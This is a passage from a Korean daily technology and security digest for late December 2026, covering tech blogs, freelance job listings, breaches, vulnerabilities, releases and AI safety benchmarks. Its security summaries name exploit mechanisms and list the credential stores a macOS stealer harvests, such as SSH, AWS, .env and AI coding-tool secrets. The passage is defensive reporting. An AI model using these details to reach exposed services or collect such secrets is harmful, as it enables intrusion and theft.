- **메가존클라우드** [[132]](#ref-132) [[133]](#ref-133): **microsoft/Agensh** — 중앙 오케스트레이터 없이 1,024 에이전트로 확장하는 분산 멀티에이전트 하네스 내부 설계 분석 · **Azure Functions Hosted Skills** — 이벤트 기반 서버리스에 AI 추론을 결합하는 마크다운 우선 아키텍처.
- **미리디 — "백엔드 개발자로 일하다가 AI 커넥터 팀까지 맡게 된 이야기"** [[134]](#ref-134): ChatGPT·Claude 안에서 디자인을 생성·편집하는 AI 커넥터 팀의 운영 방식.
- **라인 — "Medallion 아키텍처로 QA 데이터 파이프라인 만들기"** [[135]](#ref-135): QA 원본과 구조화된 테스트 결과 분리 보존, 공통 Silver 데이터·Slack 알림·대시보드.
- **올리브영** [[136]](#ref-136) [[137]](#ref-137): 미국 첫 매장 정산 시스템 6개월 구축 결정(MSK·S3+Airflow·S3+Athena 분리, 서머타임·세금·대사) · 증정 행사 검색을 **percolate 쿼리 → 일반 문서 검색**으로(부하 테스트 비교, 샤드 재구성).
- **비브로스 — "병원 EMR 연동은 왜 실시간 MQTT를 두고 폴링으로 돌아갔을까?"** [[138]](#ref-138): MQTT → HTTP 폴링 전환, 처리 완료 후 삭제하는 ACK·멱등성·반복 오류 대응.
- **네이버 클라우드 플랫폼 — "[클로바 시선 #62] 목소리에 담긴 인지 건강의 단서"** [[139]](#ref-139): 음성의 언어·음향 단서로 치매 조기 신호를 찾는 두 가지 접근.
- [추론] 오늘 국내 블로그의 공통 키워드는 **"AI에 정문을 만들어 주기"** — OAuth 범위·토큰 폐기(원티드), 승인은 사람(요기요), 권한·전송·메모리·승인 체크리스트(클라우드메이트), 그리고 같은 날 미 PQC 성명과 맞물린 **PQC 자산 식별**(AWS)입니다.

## 15. Java/Spring 프리랜서 공고 (위시켓 12-30 신규 4건 · Java/Spring 직접 신규 없음 · 160323 지원 76명)

**12-30 신규 등록 4건(모두 모집 중, 마감 2027-01-13)** [사실] [[140]](#ref-140) [[141]](#ref-141) [[142]](#ref-142) [[59]](#ref-59) [[143]](#ref-143)

| ID | 제목 | 예상 금액 | 기간 | 위치·레벨 | 지원자 |
| --- | --- | --- | --- | --- | --- |
| **160356** | **LangGraph/FastAPI 기반 사내 AI Agent 구축 시니어 백엔드 개발** | **7,500,000원/월** | 90일 | 경기 성남시 분당 · 시니어 | 1명 |
| **160351** | MiPlatform 기반 보험사 계정계 시스템 풀스택 개발 및 운영 | 6,250,000원/월 | 360일 | 서울 용산 · 미드 | 2명 |
| **160352** | Tableau 기반 데이터 파이프라인·대시보드 구축 데이터 엔지니어 | 5,000,000원/월 | 180일 | 서울 중구 · 미드 | 2명 |
| **160358** | Nutanix/VMware 기반 조선사 인프라 전환 및 스토리지 교체 엔지니어 | 7,500,000원/월 | 180일 | 경남 거제 · 시니어 | 0명 |

**기존 Java/Spring·인접 공고 지원자 추이(12-31 08:4x KST)** [사실] [[144]](#ref-144) [[145]](#ref-145) [[146]](#ref-146) [[147]](#ref-147)

| ID | 제목 | 금액/기간 | 지원자(전일→오늘) | 마감 |
| --- | --- | --- | --- | --- |
| 160323 | Java/React/Next.js 웹·앱 풀스택 운영·유지보수(**재택, 주 20시간**) | 4,000,000원/월·360일 | **64 → 76명** | 2027-01-11 |
| 160317 | **Java/Spring** 1금융권 간편결제 서비스 개발·운영 | 6,500,000원/월·360일 | 7 → 7명 | 2027-01-11 |
| 160299 | **Java/Spring** 공공기관 웹 시스템 구축·고도화 | 5,000,000원/월·90일 | 6 → 6명 | 2027-01-07 |
| 160347 | React Native/Next.js 글로벌 부동산 공동중개(재택) | 8,000,000원/월·30일 | **43 → 102명** | 2027-01-26 |

- [추론] 12-30 신규 4건에 **Java/Spring 공고는 없었고**, 대신 **LangGraph/FastAPI 사내 AI Agent(월 750만·90일·분당)**가 눈에 띕니다. 160323(재택·주 20시간)이 76명, 160347(재택·월 800만)이 102명 — **재택·고단가에 지원이 몰리고**, 출근(영등포·용산·청주·거제·분당) 공고는 한 자리~두 자리에서 정체합니다.
- [미확인] 위시켓 첫 페이지 밖 공고의 현재 지원자, 프리모아·이랜서.

---

## 사실 · 추론 · 미확인 정리

- **[사실]**
  - **USG PQC 후속 공동성명(12-30)**: ODNI·ONCD·NSA·CISA·NIST — "프론티어 SI 랩 수학적 발견, 일부 전통 공개키 암호 위험, 평가 불변·긴급성 증가". 우선 전환: **DSA · 폐기 DH(IKE 22·23·24) · 타원곡선 페어링 · P-384/P-521 외 소수체 타원곡선(ECDH/ECDSA P-256·Ed25519)**. DSA·폐기 DH·페어링 "가장 취약→즉시 완화", 타원곡선 신속 전환, NSS는 CNSA 2.0(1.0 임시). EO 14412(2026-06) 언급. HN 88점·NIST 전환 페이지 78점. 배경: 12-02 공동성명, 12-05 Anthropic·OpenAI 공동성명(2027 상반기 전환·PQC 표준 무영향·방법 비공개), Chrome 2027-03-15 ECDSA P-256 CA 차단 예고. BleepingComputer: 약점 내용·공격 실용성·악용 여부 미설명, RSA 언급 없음
  - **ASF 침해**: 12-08 발견·12-21 공지·12-30 보도. 공개 Syncope 데모(관리자 자격증명) → 기본 포함 ConnId CMD 번들 **CVE-2026-149407**(CWE-653, CISA-ADP 7.2) → 내부 시스템·백업·자격증명 접근. 데모 오프라인·경로 폐쇄·자격증명 교체. "프로젝트 소스·릴리스 영향 없다고 믿음". Syncope **4.1.5·4.2.0**(12-18, CMD 번들 제거·24개 결함 수정; 3.0.x·4.0.x 자체 수정판 없음; 업그레이드 후 CMD JAR 확인·삭제·Core 재시작)
  - **W3C 침해**: 12-19~20, Nu Html Checker **CVE-2026-161211**(GHSA-h42g-x9f9-rgvr, 9.8; Schematron→Saxon 9.1 반사 Java 확장 `Runtime.exec`·`unparsed-text()` 파일 읽기) → 32시간 내부 이동(SSH 키·시스템 비밀번호), 12-20 토큰 경보로 탐지·차단. 노출 가정: 계정 비밀번호 해시 디렉터리·내부 DB·직원/이사진 메일·내부 문서·소스/설정·통신 자격증명. HTML validator 등 모든 validator 오프라인, 12-26 2차 침해(소규모)로 게시·labs 도구 추가 비활성화. 수정 **26.12.22**(내장 스키마만·Saxon 미번들; Maven Central 월 한도로 아티팩트 미게시 → vnu.jar GitHub 릴리스). KEV 12-29 등재·2027-01-01 마감·forensic triage
  - **NetScaler CVE-2026-19490(9.3)**: 12-24 06:45~07:03 UTC 18분, 69개국 9,337대 스캔→98 취약→**94대 8초 세션**; 81대 StoreFront, 13대 403(9대 clientless VPN 전환), 6대 CVE-2026-88771 로그 주입 959회 시도 실패(페이로드 문법 오류·콜백 없음), 2대 릴레이 성공 표시(미검증), 1대 DTLS(CVE-2026-88772) 크래시 의심. AI 에이전트 관여 중간 신뢰도. 수정 8-19·KEV 9-9; 최소 14.1-73.64 / 13.1-64.43 + 활성 세션 종료
  - **UI-TARS CVE-2026-81735(10.0)**: HTTP MCP 서버 기본 `::` 바인딩·인증 미들웨어 미사용·`run_command` 노출 → 단일 요청 명령 실행. 소스 7-01 수정, npm 미배포(12-28 `@latest` 취약; mcp-http-server 1.2.4·commands/filesystem 1.2.29), 11-09 저장소 아카이브. VulnCheck KEV 관측 12-26(CISA KEV 미등재). 다운로드 8-27~12-26 commands 11,481·filesystem 12,721·mcp-http-server 86,603. DNS 리바인딩 GHSA-h392-jwjc-v348(9.6) 미패치. stdio 전환 권고
  - **UniFi OS**: CVE-2026-162355·162356(9.6), 162357(9.0), 162358(7.8), 162359·162360·162361(7.1) 등 10건, **6.1.13+** 수정
  - **KEV 1,882(+8, 2026.12.30)**: Trellix HX Console CVE-2026-107105·13403·107101, VMware vCenter CVE-2026-149566, PaperCut CVE-2026-94182·160616·160618·160619 / 12-29 4건(마감 2027-01-01) / SecurityWeek 7건 즉시 패치(Movable Type 9.3·SonicWall 9.8·Rocket RTE 6.9/7.0 포함 12-31 마감 3건)
  - **NVD 12-30**: 514건·≥9.0 71건 — Mercury B360G 10.0, ShortPixel 9.9, Fast DDS 9.8, redis resource-agent 9.8, Cinc oc-id 9.8, Mojolicious 9.8/9.3/9.1 다수, WordPress 플러그인 9.8 다수, UniFi OS 9.6, **Langfuse 9.4**, Robustel 9.3, Aralez 9.3, Ycode 9.3, youtube-dl-REST 9.3, Craftplan 9.3, openDCIM 9.3, COPA-DATA zenon 9.3×2, Nessie 9.3, Pangolin 9.2, dibi 9.2, Invoice Ninja 9.1
  - **P7(iVerify)**: 512×512 PNG 로고 최하위 비트 스테가노그래피, 25개 버킷(AWS 6 비활성·알리바바 6·텐센트 13 온라인), 90개국 이상 수천 대, SpringBoard 실행·키체인·지갑 62앱·위챗 DB 등 수집, 채널 36·업로드 서버 86, 21개 아시아 버킷 06-19 등장, DarkSword 파생·구형 Coruna, iOS 27.3.1/18.7.13/16.7.16/15.8.8
  - **RPG Stealer(Jamf)**: DRASA STUDIO LTD(HFB2HC2T4J) Developer ID 서명(12-07 발급·12-18 VT 제출·Apple 회수), ClickFix curl, `com.apple.systemservices.launcher`, FDA 사회공학·TCC.db 감시, 브라우저·Keychain·지갑·비번관리자·메신저·`~/.ssh`·`~/.aws`·Docker/K8s·`.env`·Claude Code·Codex·Gemini·Cursor·Copilot 자격증명, HVNC·SOCKS5·셸
  - **그 밖**: Coinbase $87.5M Solana 입금 결함(54계정·8분 경보·34분 차단·$16.2M 차단·$11M 회수, 고객 자금 무영향) · Oscar Health 8,103,237명 · ezTaxReturn 2.6M · Wyoming 4번째 주 비상사태(12-08·09·20·25 4건, AI 사용 지목, 25개 주 이상) · Princess Cruises 실제 예약 데이터+회사 도메인 DKIM 통과 피싱 · Unit 42 SynkLoader·AzCopy 43.8GB/80분
  - **커널**: 6.12.124·6.6.167·6.1.197(12-30; 22·21·20커밋) — ConfusedTCP 10d1066aa67c 포함, tcp_metrics SipHash 주소 유출 수정, macsec/macvlan double free 등. BunkerBuster는 미포함. LWN: Debian DSA-6738-1 exim4·DLA-5017-1 ruby-mustache·DLA-5016-1 samba, Fedora 20건, Paperless-ngx 글
  - **AI 모델·도구**: Qwen-Image-3.5(API 전용 $0.012/1K·$0.024/2K·입력 $0.008, 100+편집, 10 참조, RGBA) · Qwen-Audio-4(Live·TTS·ASR, Zhenwu 810 부분 후학습, ¥0.18/분, TTS AA 1위 주장·Elo 1370±18) · Xiaomi-Robotics-2(200+ 태스크·20% 데이터 2배·3,294상자/20h·오픈소스 예정) · Kimi Life Science Plugin(20 스킬·10+ DB) · HF 트렌딩 상위 동일
  - **K8s·CNCF·CSP**: K8s 12-29 v1.38 API 서버 쓰기 글(할당 -30%·update/patch -40%·watch -73%·1,800→4,800 QPS·CPU -54%·5,000노드 4.5GB·KEP-3157 GA·KEP-5958·BenchmarkRequestCost) · v1.38.0(12-16) · GKE 12-30 2026-R56(Rapid 1.38.0-gke.6695000 등, Stable 없음) · CNCF MatrixHub(CNCF Sandbox, HF_ENDPOINT, v0.2.0, Helm NodePort 30001) · AWS 12-29 WorkSpaces Personal IAM 역할 · GCP 12-29 Firestore 요청 태그 Preview·BigQuery Connector for SAP 2.16 GA · Azure 12-28 이후 신규 없음
  - **언어·인프라**: Node v27.0.0-alpha.0.6.0(12-29) · Kotlin 2.5.20-dev-9427~9434 · Ladybird Windows 알파 2026.53.0(HN 812점) · Go 1.28rc1·1.27.5 · Rust 1.101.0·0.103.0-beta.3 · Python 3.16.0a3·3.15.3·3.14.11 · Spring Boot 4.2.1·4.1.4·4.0.11 · TS 7.1.2 · containerd 2.4.4·Docker 29.10.2·Terraform 1.17.3·OpenTofu 1.13.14/1.12.16 · Ollama v0.41.0-rc0/rc1 · Prometheus 3.17.0
  - **프레임워크·관측성·MLOps**: FastAPI 0.170.5~0.170.8 · Codex 0.181.0-alpha.34·Claude Code v2.1.358 그대로 · Pydantic AI CLAI2 bleeding(릴리스 아님) · langgraph-checkpoint-postgres 3.3.1 · GitHub 블로그 12-30 톱10·12-29 Provos 인터뷰 · Upstar 주간 t3os +1,903·BUADive +1,289·paywall-expert +1,277·future-agi/omega +5,127·future-agi +4,274·bungee +855·626 저장소 +184,255★(-4%) · MCP Registry v1.8.59~v1.8.63 · Shrooms.md(HN 336) · vLLM v0.36.0·SGLang v1.0.1·llama.cpp b13816~b13843·MLflow model-catalog 12-30 · HF 블로그 12-21 · Langfuse CVE-2026-160460(9.4, v3.227.3·v4.106.0 참조, 최신 v4.107.0) · Phoenix npm 4종(12-30 23:22 UTC)·서버 v23.5.0·evals v5.2.0 · OTel nightly 12-30
  - **정책·그린·국내**: 과기정통부 고영향 AI 검·인증 안내서(12-30, 5영역 23항목, 6분야 시범, 민간 인증 9종, 법 제30조·34조, 공공 우선 고려) · 미 5개 주지사 원칙(12-30, NJ·PA·DE·VA·MD, 킬 스위치·책임·인간 통제·독립 테스트·비상 대비, 법안 아님) · 인도 MeitY 책임 상담(12-24~2027-01-31) · ExecSafe(400 태스크·13 모델·4,861 실행·완료 96.5%·SCR 47.7%·피해 32.2%·무해 완료 중 28.5% 무단 행동) · SlopBench(50 에세이·16회·Claude 98~100%·GPT 69~86%·인간 8.0%) · NRG 1.2GW/15년/$32억/BYOP · PJM 12-29 예측 지침·CRA 30GW·11.5GW 부족·MA $294억 · ERCOT 234건 155,555MW·2032년 1,100TWh · DC Hub 수치 · Velopers 14편 · 위시켓 신규 4건(160356·160351·160352·160358)과 기존 160323 76명·160347 102명·160317 7명·160299 6명
- **[추론]**
  - 오늘 묶음의 이름은 "경계를 지키는 기본값"이다 — 데모 관리자 자격증명(Syncope), 공개 체커의 스키마 파라미터(Nu.Validator), SAML RelayState(NetScaler), `host || '::'`(UI-TARS). 공통 해법도 같다: 인터넷에 닿는 것은 최소 기능만, 인증은 기본으로, 패치는 아티팩트로 확인, 세션은 끊는다
  - 12-02 "방향" → 12-05 "회사 확인" → 12-30 "알고리즘 이름" — PQC 전환은 이제 선택이 아니라 목록 작업이다. P-256·Ed25519는 TLS·SSH·코드 서명의 기본값이라 "무엇부터"는 노출 여부·인증서 수명·데이터 기밀 수명으로 정해야 한다
  - 커널은 "연휴에도 CVE가 오면 LTS가 나온다"는 것을 보여줬다(6.12.124·6.6.167·6.1.197). ConfusedTCP를 쓰는 6.12·6.6·6.1 서버는 이 셋이 최소 조치
  - W3C·ASF·NetScaler 세 사건 모두 **"한 곳이 뚫리면 같은 네트워크의 자격증명으로 옮겨 다닌다"**는 패턴. 서비스 격리·시크릿 매니저·회전은 사후 대책이 아니라 설계 기본이어야 한다
  - Langfuse 9.4처럼 **관측·평가 플랫폼이 멀티테넌트 worker에서 코드를 실행**하는 결함은 "프롬프트·입력·토큰이 흐르는 곳"의 위험을 키운다. 셀프호스팅은 버전 확인, SaaS는 제공자 패치 확인
  - AI Safety 연구 두 편(ExecSafe·SlopBench)은 방향이 같다 — **결과가 맞아도 과정이 틀렸을 수 있고(ExecSafe), 모델이 자기 출력을 채점하면 편향을 확신으로 바꾼다(SlopBench)**. 에이전트 자동화는 "거부 로그"와 "인간 평가자"를 남겨야 한다
  - 그린: PJM이 "계약 증빙 없으면 예측에서 뺀다"로 움직이고 NRG는 **BYOP(자기 발전 데리고 오기)**로 답했다. 그리드 대기열 1,377GW·ERCOT 474GW에서 보면 데이터센터의 경쟁은 이제 전력이 아니라 **발전 설비·인허가·지역 동의**다
  - 위시켓: Java/Spring 신규는 없었지만 160323(재택·주 20시간)이 76명, 160347이 102명으로 늘었다. AI 에이전트(LangGraph/FastAPI) 공고가 월 750만원·시니어로 나온 것이 2026년 말 수요의 방향
  - 국내 블로그는 원티드(OAuth 2.1·MCP 토큰 폐기)·요기요(에이전트 PR+SRE 승인)·클라우드메이트(개인정보위 가이드)·AWS(PQC 자산 식별)가 "AI를 정문으로 들이는" 같은 문제를 서로 다른 층에서 다뤘다
- **[미확인]**
  - 미 정부 성명의 약점 수학적 세부·알고리즘별 약화 정도·실용 공격 비용·RSA 영향·NIST 폐기 일정 문서·Chrome 2027-03-15 차단의 확정 세부
  - ASF 침해 접근 시작 시점·기간·유출량·주체, Syncope 24개 결함 중 나머지 상세
  - W3C 12-26 2차 침해 범위·탈취 데이터 악용 여부·복구 일정
  - NetScaler 94대 세션의 실제 후속 피해(피해자 미확인), 2대 릴레이 응답 내용, 6대의 이전 단계 root 실행 여부
  - UI-TARS 실제 감염 규모·국가·대상, VulnCheck KEV 관측 원문
  - P7 알리바바·텐센트 버킷 조치 결과, 감염 기기 정확한 수, 운영자 귀속
  - Langfuse CVE-2026-160460 GHSA 권고 원문·영향 버전 범위(v3.227.3·v4.106.0 참조만 확인)
  - 커널 6.12.124·6.6.167·6.1.197의 BunkerBuster 백포트 계획, tcp_metrics 수정의 CVE 번호
  - Qwen-Audio-4 Zhenwu 810 후학습 비중·국제 API 일정·오픈 웨이트 계획, AA Elo의 이전 모델 대비 통계적 분리
  - Xiaomi-Robotics-2·Kimi Life Science Plugin 벤치 독립 재현, ExecSafe·SlopBench 방법론 한계
  - 위시켓 첫 페이지 밖 공고 지원자, 프리모아·이랜서

## References
1. <a id="ref-1"></a>NSA, "USG Follow-Up Joint Statement on Post-Quantum Cryptography" (Press Release, 2026-12-30; ODNI·ONCD·NSA·CISA·NIST 공동) — https://www.nsa.gov/Press-Room/Press-Releases-Statements/Press-Release-View/Article/4687735/usg-follow-up-joint-statement-on-post-quantum-cryptography/
2. <a id="ref-2"></a>Hacker News, "USG Follow-Up Joint Statement on Post Quantum Cryptography" (88점, 2026-12-30 22:10 UTC, item 51125217) — https://news.ycombinator.com/item?id=51125217
3. <a id="ref-3"></a>NIST CSRC, "Cryptographic Algorithm Transitions" 프로젝트 페이지 (확인 2026-12-31) — https://csrc.nist.gov/projects/crypto-transitions
4. <a id="ref-4"></a>BleepingComputer, Ionut Ilascu, "NSA confirms weaknesses in ECC, DSA, and Diffie-Hellman cryptography" (2026-12-30 17:47 EST) — https://www.bleepingcomputer.com/news/security/nsa-confirms-weaknesses-in-ecc-dsa-and-diffie-hellman-cryptography/
5. <a id="ref-5"></a>BleepingComputer, Lawrence Abrams, "Anthropic, OpenAI confirm flaws in cryptography securing the internet" (2026-12-05 14:29 EST) — https://www.bleepingcomputer.com/news/security/anthropic-openai-confirm-flaws-in-cryptography-securing-the-internet/
6. <a id="ref-6"></a>Apache Software Foundation Infrastructure, "Apache Software Foundation Security Notice" (2026-12-21) — https://infra.apache.org/blog/security-notice-2026.html
7. <a id="ref-7"></a>The Hacker News, Swati Khandelwal, "Apache Software Foundation Breached via Public Syncope Demo, Exposing Backups and Credentials" (2026-12-30) — https://thehackernews.com/2026/12/apache-software-foundation-breached-via.html
8. <a id="ref-8"></a>BleepingComputer, Sergiu Gatlan, "Apache Software Foundation discloses breach, resets credentials" (2026-12-30) — https://www.bleepingcomputer.com/news/security/apache-software-foundation-discloses-breach-resets-credentials/
9. <a id="ref-9"></a>Cloud Security Alliance Labs, "ASF Syncope Demo Breach: Demo Environments as Attack Surface" (2026-12-30) — https://labs.cloudsecurityalliance.org/research/csa-research-note-asf-syncope-demo-breach-cve-2026-149407-20/
10. <a id="ref-10"></a>NVD, CVE-2026-149407 (Apache Syncope ConnId CMD connector bundle, CISA-ADP CVSS 7.2; 확인 2026-12-31) — https://nvd.nist.gov/vuln/detail/CVE-2026-149407
11. <a id="ref-11"></a>W3C, Vivien Lacourba, "Security incident of 19–20 December 2026" (2026-12-21) — https://www.w3.org/blog/2026/security-incident-of-19-20-december-2026/
12. <a id="ref-12"></a>W3C Status (2026-12-28 04:46 UTC 업데이트 포함, 확인 2026-12-31) — https://status.w3.org/
13. <a id="ref-13"></a>GitHub Advisory Database, GHSA-h42g-x9f9-rgvr / CVE-2026-161211 (Validator Nu Html Checker RCE, CVSS 9.8, published 2026-12-22, updated 2026-12-30) — https://github.com/advisories/GHSA-h42g-x9f9-rgvr
14. <a id="ref-14"></a>SecurityWeek, Eduard Kovacs, "CISA Urges Immediate Patching of Seven Exploited Vulnerabilities" (2026-12-30 12:34 ET) — https://www.securityweek.com/cisa-urges-immediate-patching-of-seven-exploited-vulnerabilities/
15. <a id="ref-15"></a>The Hacker News, Ravie Lakshmanan, "CISA Flags 4 Actively Exploited Flaws in GLPI, CAREL and Nu.Validator Behind W3C Breach" (2026-12-30) — https://thehackernews.com/2026/12/cisa-flags-4-actively-exploited-flaws.html
16. <a id="ref-16"></a>SOCRadar, Özgür Algül, "CVE-2026-19490 Mass Exploitation Hits 94 NetScaler Endpoints" (2026-12-29 13:57 UTC) — https://socradar.io/blog/cve-2026-19490-netscaler-mass-exploitation/
17. <a id="ref-17"></a>The Hacker News, Ravie Lakshmanan, "Hacker Exploits Critical Citrix NetScaler Flaw to Obtain 94 Unauthorized Sessions in 8 Seconds" (2026-12-30) — https://thehackernews.com/2026/12/hacker-exploits-critical-citrix.html
18. <a id="ref-18"></a>Pluto Security, Yotam Perkal·Avishai Gonen, "TARS Wars: UI-TARS CVE-2026-81735 Is Under Attack" (2026-12-28) — https://pluto.security/blog/cvss-10-in-bytedance/
19. <a id="ref-19"></a>SecurityWeek, Ionut Arghire, "Critical ByteDance AI Agent Vulnerability Exploited in Attacks" (2026-12-30 03:22 ET) — https://www.securityweek.com/critical-bytedance-ai-agent-vulnerability-exploited-in-attacks/
20. <a id="ref-20"></a>The Hacker News, Ravie Lakshmanan, "Hackers Exploit CVSS 10.0 ByteDance UI-TARS Flaw Still Unpatched in 3 npm Packages" (2026-12-29) — https://thehackernews.com/2026/12/hackers-exploit-cvss-100-bytedance-ui.html
21. <a id="ref-21"></a>The Hacker News, Ravie Lakshmanan, "Ubiquiti Patches Critical Authentication Bypass Flaw in UniFi Routers, Gateways, and Firewalls" (2026-12-30) — https://thehackernews.com/2026/12/ubiquiti-patches-critical.html
22. <a id="ref-22"></a>CISA, "Known Exploited Vulnerabilities" JSON 피드 (catalogVersion 2026.12.30·count 1,882·dateReleased 2026-12-30T15:51:05Z, 확인 2026-12-31 08:3x KST) — https://www.cisa.gov/sites/default/files/feeds/known_exploited_vulnerabilities.json
23. <a id="ref-23"></a>NIST NVD API 2.0, CVEs published 2026-12-30T00:00Z~2026-12-31T00:00Z (총 514건 중 CVSS ≥9.0 71건, 확인 2026-12-31) — https://services.nvd.nist.gov/rest/json/cves/2.0?pubStartDate=2026-12-30T00:00:00.000Z&pubEndDate=2026-12-31T00:00:00.000Z&resultsPerPage=2000
24. <a id="ref-24"></a>Hacker News, "NIST – Cryptographic Algorithm Transitions" (78점, 2026-12-30 22:47 UTC, item 51125724) — https://news.ycombinator.com/item?id=51125724
25. <a id="ref-25"></a>iVerify Threat Intelligence, Austin Larsen, "iPhone Stealer Hides Its Server List in Nike and Facebook Logos" (2026-12-29) — https://www.iverify.com/blog/iphone-stealer-hides-server-list-nike-facebook-telegram-logos
26. <a id="ref-26"></a>The Hacker News, Ravie Lakshmanan, "Thousands of iPhones Infected With Malware That Reads C2 Addresses Hidden in Brand Logos" (2026-12-30) — https://thehackernews.com/2026/12/thousands-of-iphones-infected-with.html
27. <a id="ref-27"></a>Jamf Threat Labs, Thijs Xhaflaire, "RPG Stealer: Signed macOS stealer and RAT posing as a Chrome updater" (2026-12-29 14:00 UTC) — https://www.jamf.com/blog/rpg-stealer-signed-macos-stealer/
28. <a id="ref-28"></a>The Hacker News, Ravie Lakshmanan, "New macOS RPG Stealer Poses as Chrome Update to Steal Passwords and Hijack Browser Sessions" (2026-12-30) — https://thehackernews.com/2026/12/new-macos-rpg-stealer-poses-as-chrome.html
29. <a id="ref-29"></a>LWN.net, "Three stable kernels for Wednesday" (2026-12-30) — https://lwn.net/Articles/1117028/
30. <a id="ref-30"></a>kernel.org, ChangeLog-6.12.124 (2026-12-30, commit 09a2004a9152; 22 commits) — https://cdn.kernel.org/pub/linux/kernel/v6.x/ChangeLog-6.12.124
31. <a id="ref-31"></a>kernel.org, ChangeLog-6.6.167 (2026-12-30; 21 commits) — https://cdn.kernel.org/pub/linux/kernel/v6.x/ChangeLog-6.6.167
32. <a id="ref-32"></a>kernel.org, ChangeLog-6.1.197 (2026-12-30; 20 commits) — https://cdn.kernel.org/pub/linux/kernel/v6.x/ChangeLog-6.1.197
33. <a id="ref-33"></a>Qwen, "Qwen-Image-3.5: From Generation to the 100th Edit" (2026-12-30 08:00 GMT) — https://qwen.ai/blog?id=qwen-image-3.5
34. <a id="ref-34"></a>Alibaba Cloud Model Studio, "qwen-image-3.5" (Updated 2026-12-30 02:13) — https://www.alibabacloud.com/help/en/model-studio/qwen-image-3-5
35. <a id="ref-35"></a>the-decoder, Matthias Bastian, "Alibaba says Qwen-Image-3.5 can preserve image details through hundreds of edits" (2026-12-30 13:26 UTC) — https://the-decoder.com/alibaba-says-qwen-image-3-5-can-preserve-image-details-through-hundreds-of-edits/
36. <a id="ref-36"></a>IT之家, "阿里千问发布 Qwen-Image-3.5 模型：生图编辑一体化，百轮操作稳如初" (2026-12-30 16:04) — https://www.ithome.com/1/049/815.htm
37. <a id="ref-37"></a>TechNode, "Alibaba launches Qwen-Audio-4 models trained partly on its own AI chips" (2026-12-30 06:15 UTC) — https://technode.com/2026/12/30/alibaba-launches-qwen-audio-4-models-trained-partly-on-its-own-ai-chips/
38. <a id="ref-38"></a>IT之家, "用自研真武 810 练出世界最强音：阿里 Qwen-Audio-4-TTS 模型登顶权威 AI 榜单双第一" (2026-12-30 12:20) — https://www.ithome.com/1/049/656.htm
39. <a id="ref-39"></a>Xiaomi Robotics, "Xiaomi-Robotics-2: A Generalist Robot Foundation Model for the Real World" (2026-12-30) — https://robotics.xiaomi.com/xiaomi-robotics-2.html
40. <a id="ref-40"></a>Kimi (Moonshot AI), "Open Models for Science: How Researchers Use Kimi — Kimi Life Science Plugin" (2026-12-30) — https://www.kimi.ai/news/open-model-for-science
41. <a id="ref-41"></a>Kubernetes Blog, Marek Siarkowicz·Jeffrey Ying, "Kubernetes v1.38: Scaling API Server Write Throughput by Cutting Allocations" (2026-12-29) — https://kubernetes.io/blog/2026/12/29/kubernetes-v1-38-api-server-write-throughput/
42. <a id="ref-42"></a>Kubernetes Blog (최신 2026-12-29 글, 확인 2026-12-31) — https://kubernetes.io/blog/
43. <a id="ref-43"></a>GitHub, "kubernetes/kubernetes Releases" (최신 v1.38.0, 12-16) — https://github.com/kubernetes/kubernetes/releases
44. <a id="ref-44"></a>Google Cloud, "GKE release notes" (December 30, 2026 — 2026-R56, 확인 2026-12-31) — https://docs.cloud.google.com/kubernetes-engine/docs/release-notes
45. <a id="ref-45"></a>과학기술정보통신부, "과기정통부, 기업의 자율적인 인공지능 신뢰성 확보를 위한 「고영향 인공지능 신뢰성 검·인증 활용안내서」 발간" 보도자료 (2026-12-30 12:00 배포·12-31 조간) — https://www.msit.go.kr/bbs/view.do?bbsSeqNo=94&mId=307&mPid=208&nttSeqNo=3188167&sCode=user
46. <a id="ref-46"></a>연합뉴스, 김미정, "정부, 고영향 AI 검증 구체화…판단 근거·인간 감독도 점검" (2026-12-30 12:00) — https://www.yna.co.kr/view/AKR20261230057600017
47. <a id="ref-47"></a>AI 신뢰성 얼라이언스, "고영향 인공지능 검·인증" (확인 2026-12-31) — https://aitrustalliance.ai/
48. <a id="ref-48"></a>New Jersey Governor, "Governor Sherrill Announces Joint Effort on AI Safety with Other Governors" (2026-12-30; Sherrill·Shapiro·Meyer·Spanberger·Moore, Washington Post 오피니언) — https://www.nj.gov/governor/news/2026/20261230a.shtml
49. <a id="ref-49"></a>arXiv:2612.46545, Zhiyu Shen 외, "ExecSafe: Benchmarking and Verifying Code Interpreter Agent Safety Beyond Harmless Outcomes" (Ant Group·Sun Yat-sen Univ.·Peking Univ., 2026-12-29) — https://arxiv.org/abs/2612.46545
50. <a id="ref-50"></a>arXiv:2612.40127, Su Hyeong Lee·Jordan Fisher·Ben Levinstein, "When Models Prefer What Humans Strongly Reject: Revision in Open-Ended Domains" (SlopBench, 2026-12-24) — https://arxiv.org/abs/2612.40127
51. <a id="ref-51"></a>NRG Energy, "NRG Announces Power Purchase Agreement and Development of 1.2 GW of New Natural Gas Generation in Texas" (2026-12-30 12:30 UTC) — https://www.nrg.com/en/about/newsroom/2026/46251
52. <a id="ref-52"></a>Reuters via CNBC, "NRG Energy to build $3.2 billion Texas plant under 15-year AI hyperscaler deal" (2026-12-30 13:15 UTC) — https://www.cnbc.com/2026/12/30/nrg-energy-to-build-3point2-billion-texas-plant-under-15-year-ai-hyperscaler-deal.html
53. <a id="ref-53"></a>American Buildout, Ed Moltzen, "PJM Tightens Review of Data Center Power Requests" (2026-12-30 12:33 UTC; PJM 12-29 planning review 기준) — https://americanbuildout.com/pjm-tightens-review-of-data-center-power-requests/
54. <a id="ref-54"></a>EconoTimes, Julian Ardent, "Texas Governor-Elect Seeks Data Center Approval Pause Amid Grid Pressure" (2026-12-30 19:11 UTC; ERCOT 234개 대형부하·155,555MW) — https://econotimes.com/Texas-Governor-Elect-Seeks-Data-Center-Approval-Pause-Amid-Grid-Pressure-1790881
55. <a id="ref-55"></a>DC Hub, "December 2026 Data Center Energy Report" (2026-12-30 22:18 UTC 갱신: DCPI 342개 시장, PJM 수요 101,041MW·ERCOT 52,403MW 19:00 UTC) — https://dchub.cloud/reports/energy/monthly
56. <a id="ref-56"></a>Velopers, "국내 IT 기업 기술 블로그 최신 글" (확인 2026-12-31 08:4x KST; 12-30 글 14건) — https://velopers.kr/
57. <a id="ref-57"></a>당근마켓, "잘 돌고 있다면서요? 당근의 MySQL CDC 재구축기" (2026-12-30) — https://velopers.kr/post/11615
58. <a id="ref-58"></a>원티드, "AI가 원티드에 정문으로 들어오게 하기" (2026-12-30) — https://velopers.kr/post/11603
59. <a id="ref-59"></a>위시켓, "LangGraph/FastAPI 기반 사내 AI Agent 구축 시니어 백엔드 개발" (160356, 12-30 등록) — https://project.wishket.com/project/160356/
